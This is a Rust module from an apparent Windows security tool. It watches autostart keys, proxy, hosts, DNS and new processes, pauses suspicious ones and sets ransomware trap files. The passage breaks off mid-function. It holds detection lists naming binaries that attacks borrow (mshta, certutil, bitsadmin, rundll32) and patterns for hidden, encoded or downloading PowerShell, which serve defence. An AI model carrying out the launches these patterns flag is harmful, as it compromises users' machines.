//! The guard: Protection in real time, quietly, while DelphEye runs (window or tray).
//!
//! Every few seconds it compares the places attacks change with how they were a moment ago:
//!   * autostart lists (Run, RunOnce, policy Run, the legacy Load/Run, Winlogon, IFEO debuggers);
//!   * the web proxy, the hosts file, DNS servers;
//!   * newly started programs: what they were started with, and whether they wear a Windows name.
//!
//! Something new and dangerous gets a first answer at once — only answers that can be undone:
//!   * a dangerous autostart entry is taken out (its value kept in the journal, one click puts it back);
//!   * a proxy that suddenly appeared is switched back to what it was;
//!   * a program started with an attack-like command, or impostor, is paused (not killed): the person
//!     resumes or ends it.
//! Everything else is reported. Each answer and report unfolds from the island (or as a notification)
//! and stays in the journal. The automatic answers can be switched off; the reports stay.

use std::collections::HashSet;
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::Duration;

use serde::Serialize;
use serde_json::{Value, json};
use sysinfo::{ProcessRefreshKind, ProcessesToUpdate, System, UpdateKind};
use tauri::{AppHandle, Manager, State};
use winreg::RegKey;
use winreg::enums::{HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, KEY_READ, KEY_SET_VALUE, KEY_WOW64_32KEY, KEY_WOW64_64KEY};

use super::finding::Severity;
use super::patterns::{self, command_risk};
use crate::journal::Journal;

/// The full sweep when the nervous system is silent.
const TICK: Duration = Duration::from_secs(3);
/// The full sweep as a safety net while notices arrive.
const SWEEP: Duration = Duration::from_secs(10);
/// How often newly started programs are looked at (Windows sends no notice for them without admin rights).
const PROCESS_TICK: Duration = Duration::from_millis(1500);

#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Held {
    pub pid: u32,
    pub name: String,
    pub cmd: String,
    pub reason: String,
    pub at: i64,
}

#[derive(Default)]
pub struct GuardState {
    held: Mutex<Vec<Held>>,
    running: AtomicBool,
}

fn now() -> i64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs() as i64).unwrap_or(0)
}

// ───────────────────────── what is watched ─────────────────────────

/// An autostart value: which hive and view, the key, the value's name and command.
#[derive(Clone, PartialEq, Eq, Hash, Debug)]
pub struct Entry {
    pub machine: bool,
    pub wow32: bool,
    pub path: String,
    pub name: String,
    pub value: String,
    /// Removing it is a safe first answer (a run list), not a Windows setting (Winlogon, IFEO).
    pub removable: bool,
}

fn hive(machine: bool) -> RegKey {
    RegKey::predef(if machine { HKEY_LOCAL_MACHINE } else { HKEY_CURRENT_USER })
}

fn flags(wow32: bool) -> u32 {
    if wow32 { KEY_WOW64_32KEY } else { KEY_WOW64_64KEY }
}

const RUN_LISTS: &[(bool, bool, &str)] = &[
    (false, false, r"Software\Microsoft\Windows\CurrentVersion\Run"),
    (false, false, r"Software\Microsoft\Windows\CurrentVersion\RunOnce"),
    (false, false, r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run"),
    (true, false, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
    (true, true, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
    (true, false, r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"),
    (true, false, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run"),
];

pub fn autostart() -> Vec<Entry> {
    let mut out = Vec::new();
    for &(machine, wow32, path) in RUN_LISTS {
        let Ok(key) = hive(machine).open_subkey_with_flags(path, KEY_READ | flags(wow32)) else { continue };
        for (name, data) in key.enum_values().flatten() {
            out.push(Entry { machine, wow32, path: path.into(), name, value: data.to_string().trim_matches('\0').to_string(), removable: true });
        }
    }
    let legacy = r"Software\Microsoft\Windows NT\CurrentVersion\Windows";
    if let Ok(key) = hive(false).open_subkey(legacy) {
        for name in ["Load", "Run"] {
            if let Ok(v) = key.get_value::<String, _>(name) {
                if !v.trim_matches('\0').trim().is_empty() {
                    out.push(Entry { machine: false, wow32: false, path: legacy.into(), name: name.into(), value: v.trim_matches('\0').into(), removable: true });
                }
            }
        }
    }
    let winlogon = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
    for machine in [true, false] {
        if let Ok(key) = hive(machine).open_subkey(winlogon) {
            for name in ["Shell", "Userinit"] {
                if let Ok(v) = key.get_value::<String, _>(name) {
                    out.push(Entry { machine, wow32: false, path: winlogon.into(), name: name.into(), value: v.trim_matches('\0').into(), removable: false });
                }
            }
        }
    }
    let ifeo = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options";
    if let Ok(root) = hive(true).open_subkey_with_flags(ifeo, KEY_READ | KEY_WOW64_64KEY) {
        for exe in root.enum_keys().flatten() {
            if let Ok(debugger) = root.open_subkey(&exe).and_then(|k| k.get_value::<String, _>("Debugger")) {
                out.push(Entry { machine: true, wow32: false, path: format!(r"{ifeo}\{exe}"), name: "Debugger".into(), value: debugger, removable: false });
            }
        }
    }
    out
}

/// How dangerous a new autostart entry is, with a reason code.
pub fn judge_entry(e: &Entry) -> Option<(Severity, &'static str)> {
    let command = crate::startup::expand(&e.value);
    if let Some(r) = command_risk(&command) {
        return Some(r);
    }
    if e.path.ends_with("Image File Execution Options") || e.path.contains("Image File Execution Options\\") {
        return Some((Severity::High, "ifeo"));
    }
    if e.path.ends_with("Winlogon") {
        let v = command.to_lowercase();
        let normal = match e.name.as_str() {
            "Shell" => v.is_empty() || v == "explorer.exe" || v == "explorer",
            _ => v.split(',').map(str::trim).filter(|p| !p.is_empty()).all(|p| p.ends_with("userinit.exe")),
        };
        return (!normal).then_some((Severity::High, "winlogon"));
    }
    let program = crate::leftovers::command_path(&command).map(|p| p.display().to_string().to_lowercase()).unwrap_or_default();
    let file = program.rsplit('\\').next().unwrap_or("");
    if patterns::double_extension(file) || patterns::lookalike(file).is_some() {
        return Some((Severity::High, "disguised"));
    }
    if patterns::in_risky_folder(&program) {
        return Some((Severity::Medium, "runs-from-temp"));
    }
    if e.path.contains("Policies") || e.path.ends_with(r"CurrentVersion\Windows") {
        return Some((Severity::Medium, "policy-run"));
    }
    None
}

#[derive(Clone, PartialEq, Eq, Debug, Default)]
pub struct Proxy {
    pub enable: u32,
    pub server: String,
    pub pac: String,
}

const INTERNET: &str = r"Software\Microsoft\Windows\CurrentVersion\Internet Settings";

fn proxy() -> Proxy {
    let Ok(key) = hive(false).open_subkey(INTERNET) else { return Proxy::default() };
    Proxy { enable: key.get_value("ProxyEnable").unwrap_or(0), server: key.get_value("ProxyServer").unwrap_or_default(), pac: key.get_value("AutoConfigURL").unwrap_or_default() }
}

fn set_proxy(p: &Proxy) -> bool {
    let Ok(key) = hive(false).open_subkey_with_flags(INTERNET, KEY_READ | KEY_SET_VALUE) else { return false };
    let mut ok = key.set_value("ProxyEnable", &p.enable).is_ok();
    ok &= if p.server.is_empty() { key.delete_value("ProxyServer").is_ok() || key.get_value::<String, _>("ProxyServer").is_err() } else { key.set_value("ProxyServer", &p.server).is_ok() };
    ok &= if p.pac.is_empty() { key.delete_value("AutoConfigURL").is_ok() || key.get_value::<String, _>("AutoConfigURL").is_err() } else { key.set_value("AutoConfigURL", &p.pac).is_ok() };
    ok
}

/// A proxy that sends web traffic to another machine — or a script that decides where it goes.
pub fn foreign_proxy(p: &Proxy) -> bool {
    let local = |s: &str| s.split(';').all(|part| {
        let host = part.rsplit('=').next().unwrap_or(part).trim();
        host.is_empty() || host.starts_with("127.") || host.starts_with("localhost") || host.starts_with("[::1]")
    });
    (p.enable == 1 && !p.server.is_empty() && !local(&p.server)) || !p.pac.is_empty()
}

// ───────────────────────── pausing a program ─────────────────────────

fn nt(name: &[u8]) -> Option<unsafe extern "system" fn(windows::Win32::Foundation::HANDLE) -> i32> {
    use windows::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
    use windows::core::{PCSTR, w};
    // SAFETY: ntdll is always loaded; the looked-up functions take one process handle and return NTSTATUS.
    unsafe {
        let module = GetModuleHandleW(w!("ntdll.dll")).ok()?;
        GetProcAddress(module, PCSTR(name.as_ptr())).map(|f| std::mem::transmute(f))
    }
}

/// Pauses (or resumes) every thread of a process: it stays exactly as it was, doing nothing.
fn pause(pid: u32, on: bool) -> bool {
    use windows::Win32::Foundation::CloseHandle;
    use windows::Win32::System::Threading::{OpenProcess, PROCESS_SUSPEND_RESUME};
    let Some(call) = nt(if on { b"NtSuspendProcess\0" } else { b"NtResumeProcess\0" }) else { return false };
    // SAFETY: a handle we opened, used once and closed.
    unsafe {
        let Ok(h) = OpenProcess(PROCESS_SUSPEND_RESUME, false, pid) else { return false };
        let status = call(h);
        let _ = CloseHandle(h);
        status >= 0
    }
}

/// How dangerous a program that just started is: attack-like command line, or a disguise.
pub fn judge_process(name: &str, exe: Option<&str>, cmd: &str, windows_lower: &str) -> Option<(Severity, &'static str)> {
    let n = name.to_lowercase();
    if patterns::SYSTEM_NAMES.contains(&n.as_str()) {
        if let Some(e) = exe.map(str::to_lowercase).filter(|e| !e.starts_with(windows_lower)) {
            let _ = e;
            return Some((Severity::High, "masquerade"));
        }
    } else if patterns::lookalike(&n).is_some() {
        return Some((Severity::High, "lookalike"));
    }
    if patterns::double_extension(&n) {
        return Some((Severity::High, "double-extension"));
    }
    command_risk(cmd)
}

/// Whether a judged start is clear enough to pause without asking. Only combinations ordinary tools do not
/// use: fetching and running code from the internet, hidden encoded PowerShell, or a disguise. A local
/// `Invoke-Expression` alone is how many developer tools and shells launch scripts: it is reported only.
pub fn pausable(reason: &str, cmd: &str) -> bool {
    let c = cmd.to_lowercase();
    let hidden = ["-w hidden", "-windowstyle hidden", "-win hidden", "-window hidden"].iter().any(|h| c.contains(h));
    match reason {
        "ps-download" | "mshta" | "regsvr32" | "rundll32-script" | "certutil" | "masquerade" | "lookalike" | "double-extension" => true,
        "ps-encoded" => hidden,
        _ => false,
    }
}

/// Whether a process is DelphEye itself or one of its own (the WebView that draws its window, the watchdog,
/// helpers): the guard never pauses those, whatever they do.
pub fn ours(pid: u32, sys: &System) -> bool {
    let me = std::process::id();
    let mut at = sysinfo::Pid::from_u32(pid);
    for _ in 0..16 {
        if at.as_u32() == me {
            return true;
        }
        match sys.process(at).and_then(|p| p.parent()) {
            Some(parent) if parent != at => at = parent,
            _ => return false,
        }
    }
    false
}

/// Windows' own programs that attacks borrow; any other program from the Windows folder is never blamed.
const BORROWED: &[&str] = &["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe", "bitsadmin.exe", "msiexec.exe"];

/// Browsers and their engines write caches all the time; they are never blamed for a trap (a browser that
/// encrypted files would be caught by the antivirus, not by a guess from write volume).
const BUSY_WRITERS: &[&str] = &["msedgewebview2.exe", "msedge.exe", "chrome.exe", "firefox.exe", "brave.exe", "opera.exe", "vivaldi.exe", "zen.exe", "steam.exe", "steamwebhelper.exe", "discord.exe", "code.exe", "devenv.exe", "teams.exe", "ms-teams.exe", "telegram.exe", "claude.exe"];

/// Who most likely changed a trap: the one process (not any DelphEye's — this copy's or another's —, not a
/// trusted one or a browser, not Windows' own unless borrowed) that wrote the most since the last look. Real
/// encryption rewrites file after file, so it takes several megabytes.
pub fn culprit(sys: &System, windows_lower: &str) -> Option<(u32, String, u64)> {
    sys.processes()
        .iter()
        .filter_map(|(pid, p)| {
            let name = p.name().to_string_lossy().into_owned();
            let lower = name.to_lowercase();
            let bytes = p.disk_usage().written_bytes;
            let exe = p.exe().map(|e| e.display().to_string().to_lowercase()).unwrap_or_default();
            let windows_own = exe.starts_with(windows_lower) && !BORROWED.contains(&lower.as_str());
            // Another DelphEye (an installed copy beside a test one) and its window's engine.
            let delpheye = exe.contains("delpheye") || p.cmd().iter().any(|a| a.to_string_lossy().to_lowercase().contains("delpheye"));
            (bytes >= 8 * 1024 * 1024 && !super::canary::trusted(&name) && !BUSY_WRITERS.contains(&lower.as_str()) && !windows_own && !delpheye && !ours(pid.as_u32(), sys)).then_some((pid.as_u32(), name, bytes))
        })
        .max_by_key(|x| x.2)
}

// ───────────────────────── the loop ─────────────────────────

fn lang_uk(app: &AppHandle) -> bool {
    app.state::<crate::watcher::WatcherState>().settings.lock().unwrap().lang != "en"
}

fn on(app: &AppHandle) -> bool {
    let s = app.state::<crate::watcher::WatcherState>().settings.lock().unwrap().clone();
    s.enabled && !s.off.iter().any(|k| k == "threat")
}

pub fn auto(app: &AppHandle) -> bool {
    crate::watcher::kv_get(&app.state::<Journal>(), "guard_auto").as_deref() != Some("0")
}

/// Tells the person, in their language: island or notification, and the watcher's history.
fn tell(app: &AppHandle, level: &str, uk: (String, String), en: (String, String)) {
    let (title, body) = if lang_uk(app) { uk } else { en };
    crate::watcher::raise(app, "guard", level, json!({ "title": title, "body": body }));
}

/// What the person put back on purpose: the guard leaves these alone from then on.
fn allowed(journal: &Journal) -> HashSet<String> {
    crate::watcher::kv_get(journal, "guard_allow").and_then(|v| serde_json::from_str::<Vec<String>>(&v).ok()).unwrap_or_default().into_iter().collect()
}

fn allow(journal: &Journal, key: String) {
    let mut list: Vec<String> = allowed(journal).into_iter().collect();
    if !list.contains(&key) {
        list.push(key);
        list.sort();
        crate::watcher::kv_set(journal, "guard_allow", &serde_json::to_string(&list).unwrap_or_default());
    }
}

fn entry_key(machine: bool, path: &str, name: &str, value: &str) -> String {
    format!("auto|{}|{path}|{name}|{value}", if machine { "HKLM" } else { "HKCU" })
}

fn proxy_key(p: &Proxy) -> String {
    format!("proxy|{}|{}", p.server, p.pac)
}

fn record(app: &AppHandle, details: Value) -> i64 {
    app.state::<Journal>().add("guard", 0, 1, 0, &details).unwrap_or(-1)
}

fn short(s: &str, n: usize) -> String {
    let t: String = s.chars().take(n).collect();
    if t.len() < s.len() { format!("{t}…") } else { t }
}

pub fn start(app: AppHandle) {
    std::thread::spawn(move || {
        // Let the app settle first; the guard must never slow the start.
        std::thread::sleep(Duration::from_secs(20));
        let windows_lower = crate::system::Dirs::real().map(|d| d.windows.display().to_string().to_lowercase()).unwrap_or_else(|| r"c:\windows".into());
        let elevated = crate::system::is_elevated();
        let mut entries: HashSet<Entry> = autostart().into_iter().collect();
        let mut last_proxy = proxy();
        let (hosts_text, hosts_path) = crate::system::Dirs::real().map(|d| super::tamper::hosts_file(&d.windows)).unwrap_or_default();
        let mut hosts_seen: HashSet<String> = super::tamper::hosts(&hosts_text, &hosts_path).into_iter().map(|f| f.detail).collect();
        let mut dns_seen: HashSet<String> = super::tamper::dns().into_iter().map(|f| f.title).collect();
        let mut sys = System::new().ok();
        let refresh = |sys: &mut System| sys.refresh_processes_specifics(ProcessesToUpdate::All, true, ProcessRefreshKind::nothing().with_exe(UpdateKind::OnlyIfNotSet).with_cmd(UpdateKind::OnlyIfNotSet).with_disk_usage());
        let mut pids: HashSet<u32> = HashSet::new();
        if let Some(s) = sys.as_mut() {
            refresh(s);
            pids = s.processes().keys().map(|p| p.as_u32()).collect();
        }
        let mut told: HashSet<String> = HashSet::new();
        // Started again by the watchdog: someone or something ended DelphEye without closing it.
        if std::env::args().any(|a| a == "--restarted") {
            record(&app, json!({ "action": "restarted", "name": "DelphEye" }));
            tell(&app, "risk",
                ("DelphEye закрили примусово".into(), "Його завершили не через меню (Диспетчер завдань, скрипт чи шкідлива програма). Сторож запустив його знову. Якщо це не ти — перевір «Захист».".into()),
                ("DelphEye was ended by force".into(), "It was ended outside its menu (Task Manager, a script or malware). The watchdog started it again. If it was not you — check Protection.".into()));
        }
        if super::canary::on(&app.state::<Journal>()) {
            super::canary::ensure(&app.state::<Journal>());
        }
        app.state::<GuardState>().running.store(true, Ordering::SeqCst);
        // Signals from the nervous system wake the guard at once; without them it still sweeps on its own.
        let rx = super::nerve::take_receiver();
        let mut last_sweep = std::time::Instant::now();
        let mut last_slow = std::time::Instant::now();
        let mut deaf_told = false;
        // Traps: when each was last told about, when they were last put back, and until when the folder notices
        // are our own writing.
        let mut canary_told: std::collections::HashMap<String, i64> = std::collections::HashMap::new();
        let mut canary_placed: i64 = now();
        let mut canary_quiet = std::time::Instant::now() + Duration::from_secs(3);
        loop {
            let mut woke: HashSet<super::nerve::Signal> = HashSet::new();
            match &rx {
                Some(rx) => {
                    if let Ok(s) = rx.recv_timeout(PROCESS_TICK) {
                        woke.insert(s);
                        // A burst of notices (an installer writing many values) is one look, a moment later.
                        std::thread::sleep(Duration::from_millis(150));
                        while let Ok(s) = rx.try_recv() {
                            woke.insert(s);
                        }
                    }
                }
                None => std::thread::sleep(PROCESS_TICK),
            }
            if !on(&app) {
                continue;
            }
            // The fast path beats every two seconds; when it falls silent, sweep more often and say so once.
            let alive = super::nerve::status().alive;
            if !alive && !deaf_told {
                deaf_told = true;
                crate::errlog::write("guard", "nervous system silent: sweeping every 3 s");
            }
            let sweep = last_sweep.elapsed() >= if alive { SWEEP } else { TICK };
            if sweep {
                last_sweep = std::time::Instant::now();
            }
            let slow = last_slow.elapsed() >= Duration::from_secs(30);
            if slow {
                last_slow = std::time::Instant::now();
            }
            use super::nerve::Signal as S;
            let acting = auto(&app);
            let allowed = allowed(&app.state::<Journal>());

            if sweep || woke.contains(&S::Autostart) {
            // Autostart: anything new since a moment ago.
            let now_entries: Vec<Entry> = autostart();
            for e in now_entries.iter().filter(|e| !entries.contains(e) && !allowed.contains(&entry_key(e.machine, &e.path, &e.name, &e.value))) {
                let Some((severity, reason)) = judge_entry(e) else { continue };
                let place = format!(r"{}\{}", if e.machine { "HKLM" } else { "HKCU" }, e.path);
                let can = e.removable && (!e.machine || elevated);
                if severity == Severity::High && acting && can && crate::modules::may(&app.state::<Journal>(), "guard", "autostart.remove") {
                    let removed = hive(e.machine).open_subkey_with_flags(&e.path, KEY_READ | KEY_SET_VALUE | flags(e.wow32)).and_then(|k| k.delete_value(&e.name)).is_ok();
                    if removed {
                        record(&app, json!({ "action": "autostart", "machine": e.machine, "wow32": e.wow32, "path": e.path, "name": e.name, "value": e.value, "reason": reason }));
                        tell(&app, "risk",
                            (format!("Заблоковано автозапуск: {}", e.name), format!("Нова команда в автозапуску виглядала як атака ({}). Вартовий прибрав її; повернути можна в «Захисті».", short(&e.value, 80))),
                            (format!("Autostart blocked: {}", e.name), format!("A new autostart command looked like an attack ({}). The guard took it out; it can be put back under Protection.", short(&e.value, 80))));
                        continue;
                    }
                }
                let key = format!("auto|{place}|{}|{}", e.name, e.value);
                if told.insert(key) {
                    tell(&app, if severity == Severity::High { "risk" } else { "warn" },
                        (format!("Нове в автозапуску: {}", e.name), format!("{} — {}. Відкрий «Захист», щоб перевірити.", short(&e.value, 80), place)),
                        (format!("New in autostart: {}", e.name), format!("{} — {}. Open Protection to check it.", short(&e.value, 80), place)));
                }
            }
            entries = now_entries.into_iter().collect();
            }

            if sweep || woke.contains(&S::Proxy) {
            // The web proxy: switched on towards another machine, or a configuration script set.
            let p = proxy();
            if p != last_proxy {
                if foreign_proxy(&p) && !foreign_proxy(&last_proxy) && !allowed.contains(&proxy_key(&p)) {
                    let shown = if p.pac.is_empty() { p.server.clone() } else { p.pac.clone() };
                    if acting && crate::modules::may(&app.state::<Journal>(), "guard", "proxy.revert") && set_proxy(&last_proxy) {
                        record(&app, json!({ "action": "proxy", "before": { "enable": last_proxy.enable, "server": last_proxy.server, "pac": last_proxy.pac }, "after": { "enable": p.enable, "server": p.server, "pac": p.pac } }));
                        tell(&app, "risk",
                            ("Перехоплення трафіку зупинено".into(), format!("Хтось увімкнув проксі {} — весь веб-трафік ішов би через чужий сервер. Вартовий повернув як було; якщо це ти (VPN, робота), поверни в «Захисті».", short(&shown, 60))),
                            ("Traffic interception stopped".into(), format!("Something turned on the proxy {} — all web traffic would go through a foreign server. The guard put it back; if it was you (VPN, work), restore it under Protection.", short(&shown, 60))));
                        continue;
                    }
                    tell(&app, "warn",
                        ("Увімкнено проксі".into(), format!("Веб-трафік тепер іде через {}. Якщо це не ти — перевір «Захист».", short(&shown, 60))),
                        ("A proxy was switched on".into(), format!("Web traffic now goes through {}. If it was not you — check Protection.", short(&shown, 60))));
                }
                last_proxy = p;
            }
            }

            // Hosts and DNS: on a notice, or every half minute.
            if slow || woke.contains(&S::Hosts) || woke.contains(&S::Dns) {
                if let Some(d) = crate::system::Dirs::real() {
                    let (text, path) = super::tamper::hosts_file(&d.windows);
                    for f in super::tamper::hosts(&text, &path) {
                        if f.severity >= Severity::Medium && !hosts_seen.contains(&f.detail) {
                            tell(&app, if f.severity == Severity::High { "risk" } else { "warn" },
                                (format!("Перенаправлення сайту: {}", f.title), format!("У файл hosts додано «{}». Сайт може відкриватися з чужого сервера. Перевір «Захист → Втручання».", f.detail)),
                                (format!("Site redirected: {}", f.title), format!("\u{201c}{}\u{201d} was added to the hosts file. The site may open from a foreign server. Check Protection → Tampering.", f.detail)));
                        }
                        hosts_seen.insert(f.detail);
                    }
                }
                for f in super::tamper::dns() {
                    if f.severity >= Severity::Medium && dns_seen.insert(f.title.clone()) {
                        tell(&app, "warn",
                            (format!("Змінено DNS: {}", f.title), "Комп'ютер тепер питає адреси сайтів у незнайомого сервера. Якщо це не ти — перевір «Захист → Втручання».".into()),
                            (format!("DNS changed: {}", f.title), "The computer now asks an unfamiliar server for site addresses. If it was not you — check Protection → Tampering.".into()));
                    }
                }
            }

            // Programs that just started.
            if let Some(s) = sys.as_mut() {
                refresh(s);
                let mine = std::process::id();
                let current: HashSet<u32> = s.processes().keys().map(|p| p.as_u32()).collect();
                for (pid, proc_) in s.processes().iter().filter(|(p, _)| !pids.contains(&p.as_u32()) && p.as_u32() != mine) {
                    let name = proc_.name().to_string_lossy().into_owned();
                    let exe = proc_.exe().map(|e| e.display().to_string());
                    let cmd = proc_.cmd().iter().map(|a| a.to_string_lossy()).collect::<Vec<_>>().join(" ");
                    let Some((severity, reason)) = judge_process(&name, exe.as_deref(), &cmd, &windows_lower) else { continue };
                    let pid = pid.as_u32();
                    // DelphEye's own helpers are never paused.
                    if ours(pid, s) {
                        continue;
                    }
                    if severity == Severity::High && acting && pausable(reason, &cmd) && crate::modules::may(&app.state::<Journal>(), "guard", "process.pause") && pause(pid, true) {
                        let held = Held { pid, name: name.clone(), cmd: cmd.clone(), reason: reason.into(), at: now() };
                        app.state::<GuardState>().held.lock().unwrap().push(held);
                        record(&app, json!({ "action": "pause", "pid": pid, "name": name, "cmd": cmd, "reason": reason }));
                        tell(&app, "risk",
                            (format!("Призупинено підозрілу програму: {name}"), format!("Вона запустилась так, як роблять атаки ({}). Програма зупинена, але не закрита: продовж або заверши її в «Захисті».", short(&cmd, 70))),
                            (format!("Suspicious program paused: {name}"), format!("It started the way attacks do ({}). It is paused, not closed: resume or end it under Protection.", short(&cmd, 70))));
                    } else if severity == Severity::High && told.insert(format!("proc|{name}|{cmd}")) {
                        tell(&app, if severity == Severity::High { "risk" } else { "warn" },
                            (format!("Підозрілий запуск: {name}"), format!("{}. Якщо це не ти — відкрий «Захист».", short(&cmd, 90))),
                            (format!("Suspicious start: {name}"), format!("{}. If it was not you — open Protection.", short(&cmd, 90))));
                    }
                }
                pids = current;
            }

            // Anti-ransomware traps: on a notice from the user folders, or every half minute. The notices our own
            // re-placing of a trap causes are not a trip; a trap that stays tripped is told once in ten minutes,
            // and traps are put back at most once a minute — never a loop of alerts and writes.
            let j = app.state::<Journal>();
            let ours_writing = std::time::Instant::now() < canary_quiet;
            if (slow || (woke.contains(&S::Canary) && !ours_writing)) && super::canary::on(&j) {
                let all = super::canary::tripped(&j);
                let at = now();
                let tripped: Vec<(String, &'static str)> = all.iter().filter(|(p, _)| canary_told.get(p).is_none_or(|t| at - t >= 600)).cloned().collect();
                for (p, _) in &tripped {
                    canary_told.insert(p.clone(), at);
                }
                if !all.is_empty() && at - canary_placed >= 60 {
                    canary_placed = at;
                    canary_quiet = std::time::Instant::now() + Duration::from_secs(3);
                    super::canary::ensure(&j);
                }
                if !tripped.is_empty() {
                    // The one that wrote the most just now, never DelphEye's own processes or trusted ones.
                    let writers: Vec<(u32, String, u64)> = sys.as_ref().and_then(|s| culprit(s, &windows_lower)).into_iter().collect();
                    let first = &tripped[0];
                    let mut paused = Vec::new();
                    // One disturbed trap is told about; a pause needs several at once, as encryption goes file after file.
                    if acting && all.len() >= 2 && crate::modules::may(&app.state::<Journal>(), "traps", "process.pause") {
                        for (pid, name, _) in writers.iter().take(1) {
                            if pause(*pid, true) {
                                app.state::<GuardState>().held.lock().unwrap().push(Held { pid: *pid, name: name.clone(), cmd: format!("{} {}", first.1, first.0), reason: "canary".into(), at: now() });
                                paused.push(name.clone());
                            }
                        }
                    }
                    record(&app, json!({ "action": "canary", "name": paused.first().cloned().unwrap_or_default(), "path": first.0, "what": first.1, "paused": paused }));
                    let who = if paused.is_empty() { String::new() } else { paused.join(", ") };
                    tell(&app, "risk",
                        (if who.is_empty() { "Хтось зачепив пастку від шифрувальників".into() } else { format!("Схоже на шифрувальник: призупинено {who}") },
                         format!("Файл-пастку {} ({}). Якщо це не ти — не вмикай програму знову, відкрий «Захист».", if first.1 == "gone" { "видалено або перейменовано" } else { "змінено" }, short(&first.0, 60))),
                        (if who.is_empty() { "Something touched a ransomware trap".into() } else { format!("Looks like ransomware: paused {who}") },
                         format!("A trap file was {} ({}). If it was not you — do not resume it, open Protection.", if first.1 == "gone" { "deleted or renamed" } else { "changed" }, short(&first.0, 60))));
                }
            }
        }
    });
}

// ───────────────────────── commands ─────────────────────────

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Action {
    id: i64,
    at: i64,
    details: Value,
    undone: bool,
}

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GuardView {
    running: bool,
    on: bool,
    auto: bool,
    elevated: bool,
    held: Vec<Held>,
    recent: Vec<Action>,
}

#[tauri::command]
pub fn security_guard(app: AppHandle, state: State<'_, GuardState>, journal: State<'_, Journal>) -> GuardView {
    // Programs that ended meanwhile are no longer held.
    let mut held = state.held.lock().unwrap();
    if let Ok(mut sys) = System::new() {
        sys.refresh_processes(ProcessesToUpdate::All, true);
        held.retain(|h| sys.process(sysinfo::Pid::from_u32(h.pid)).is_some());
    }
    let list = journal.list(200).unwrap_or_default();
    let undone: HashSet<i64> = list.iter().filter(|e| e.kind == "guard" && e.details["action"] == "undo").filter_map(|e| e.details["of"].as_i64()).collect();
    let recent = list
        .iter()
        .filter(|e| e.kind == "guard" && e.details["action"] != "undo")
        .take(20)
        .map(|e| Action { id: e.id, at: e.at, details: e.details.clone(), undone: undone.contains(&e.id) })
        .collect();
    GuardView { running: state.running.load(Ordering::SeqCst), on: on(&app), auto: auto(&app), elevated: crate::system::is_elevated(), held: held.clone(), recent }
}

#[tauri::command]
pub fn security_guard_auto(journal: State<'_, Journal>, on: bool) {
    crate::watcher::kv_set(&journal, "guard_auto", if on { "1" } else { "0" });
}

/// The nervous system's state: whether Windows' notices arrive, and what is watched.
#[tauri::command]
pub fn security_guard_status() -> super::nerve::Status {
    super::nerve::status()
}

/// Resumes a paused program, or ends it.
#[tauri::command]
pub fn security_guard_release(state: State<'_, GuardState>, journal: State<'_, Journal>, pid: u32, end: bool) -> bool {
    let mut held = state.held.lock().unwrap();
    let Some(i) = held.iter().position(|h| h.pid == pid) else { return false };
    let ok = if end {
        let mut sys = match System::new() { Ok(s) => s, Err(_) => return false };
        sys.refresh_processes(ProcessesToUpdate::Some(&[sysinfo::Pid::from_u32(pid)]), true);
        sys.process(sysinfo::Pid::from_u32(pid)).is_some_and(|p| p.kill())
    } else {
        pause(pid, false)
    };
    if ok {
        let h = held.remove(i);
        let _ = journal.add("guard", 0, 1, 0, &json!({ "action": if end { "end" } else { "resume" }, "pid": pid, "name": h.name }));
    }
    ok
}

/// Cuts a paused program off the network with two Windows Firewall rules (in and out). Needs administrator
/// rights; undone from the guard's list.
#[tauri::command]
pub fn security_guard_block(journal: State<'_, Journal>, pid: u32) -> Result<(), String> {
    if !crate::modules::may(&journal, "guard", "network.block") {
        return Err("module-off".into());
    }
    if !crate::system::is_elevated() {
        return Err("needs-admin".into());
    }
    let mut sys = System::new().map_err(|_| "sys")?;
    sys.refresh_processes_specifics(ProcessesToUpdate::Some(&[sysinfo::Pid::from_u32(pid)]), true, ProcessRefreshKind::nothing().with_exe(UpdateKind::Always));
    let p = sys.process(sysinfo::Pid::from_u32(pid)).ok_or("gone")?;
    let exe = p.exe().ok_or("no-exe")?.display().to_string();
    let name = p.name().to_string_lossy().into_owned();
    let rule = format!("DelphEye block {name} {pid}");
    for dir in ["in", "out"] {
        let ok = firewall(&["advfirewall", "firewall", "add", "rule", &format!("name={rule}"), &format!("dir={dir}"), "action=block", &format!("program={exe}"), "enable=yes"]);
        if !ok {
            return Err("firewall".into());
        }
    }
    journal.add("guard", 0, 1, 0, &json!({ "action": "block", "pid": pid, "name": name, "exe": exe, "rule": rule })).map_err(|e| e.to_string())?;
    Ok(())
}

fn firewall(args: &[&str]) -> bool {
    use std::os::windows::process::CommandExt;
    std::process::Command::new("netsh").args(args).creation_flags(0x0800_0000).status().is_ok_and(|s| s.success())
}

/// Puts back what the guard took out or switched back.
#[tauri::command]
pub fn security_guard_undo(journal: State<'_, Journal>, id: i64) -> Result<(), String> {
    let e = journal.get(id).map_err(|e| e.to_string())?.ok_or("gone")?;
    if e.kind != "guard" {
        return Err("kind".into());
    }
    let d = &e.details;
    match d["action"].as_str() {
        Some("autostart") => {
            let machine = d["machine"].as_bool().unwrap_or(false);
            let path = d["path"].as_str().unwrap_or_default();
            // Only the run lists the guard itself takes entries from.
            if !RUN_LISTS.iter().any(|(_, _, p)| *p == path) && !path.ends_with(r"CurrentVersion\Windows") {
                return Err("place".into());
            }
            let key = hive(machine).open_subkey_with_flags(path, KEY_READ | KEY_SET_VALUE | flags(d["wow32"].as_bool().unwrap_or(false))).map_err(|e| e.to_string())?;
